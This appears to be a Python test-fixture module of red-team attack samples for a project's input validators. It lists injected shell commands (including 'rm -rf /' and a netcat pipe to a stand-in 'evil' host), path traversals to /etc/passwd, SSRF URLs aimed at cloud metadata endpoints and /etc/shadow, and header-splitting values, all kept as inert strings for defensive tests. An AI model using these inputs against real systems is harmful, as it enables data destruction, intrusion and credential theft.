"""Hostile inputs, by kind: the red team's samples. Every check of the blue team must refuse
every sample of its kind (tests/redteam/test_*.py). Add a sample whenever an attack is met
or read about; never remove one.

These are inert strings: nothing here is run, only handed to checks that must refuse it.
"""

# a name (container, machine) that tries to be an option, a path, or a second command
NAMES = [
    "", "-rm", "--privileged", "--network=host", "a b", "a;b", "a&&b", "a|b", "a`id`", "$(id)",
    "../etc", "a/b", "A", "x" * 64, "a\nb", "a\x00b", ".hidden", "_x", "ä", "a:b", "${IFS}",
    "\u202eabc", "a\tb", "--", "-",
]

# arguments that try to start another command in a remote shell
INJECTIONS = [
    "x; rm -rf /", "x && reboot", "x || true", "$(reboot)", "`reboot`", "x | nc evil 1",
    "x > /etc/passwd", "x\nreboot", "'; reboot; '", '"; reboot; "', "x & reboot &", "${IFS}reboot",
]

# paths that try to leave their root
TRAVERSALS = [
    "../outside", "../../etc/passwd", "/etc/passwd", "a/../../b", "a/./../../b", "..",
    "a/\x00b", "//etc", "a/" + "../" * 20 + "etc",
]

# URLs that try to reach what they must not (SSRF), or smuggle credentials
URLS = [
    "http://169.254.169.254/latest/meta-data/", "http://[fd00:ec2::254]/", "http://100.100.100.200/",
    "file:///etc/shadow", "gopher://127.0.0.1:6379/_FLUSHALL", "ftp://127.0.0.1/",
    "http://user:pass@127.0.0.1/", "http://127.0.0.1@evil.example/", "http://evil.example/",
    "http://127.0.0.1.evil.example/", "http://lab.internal.evil.example/", "javascript:alert(1)",
    "http://127.0.0.1:99999/", "http://127.0.0.1/\r\nX-Injected: 1", "data:text/html,<script>",
    "http://0.0.0.0/", "http://[::ffff:169.254.169.254]/",
]

# hosts a device bridge must refuse: public, link-local, metadata, unspecified
HOSTS = ["8.8.8.8", "1.1.1.1", "169.254.169.254", "0.0.0.0", "224.0.0.1", "2001:4860:4860::8888", "fe80::1"]

# header values that try to split a response or a log line
HEADERS = ["a\r\nSet-Cookie: x=1", "a\nb", "a\x00b", "a\x1bb"]

# listen addresses that would expose a service beyond the host
BINDS = ["0.0.0.0", "::", "192.168.1.10", "10.99.0.1", "", "127.0.0.1 ", "localhost.evil.example"]
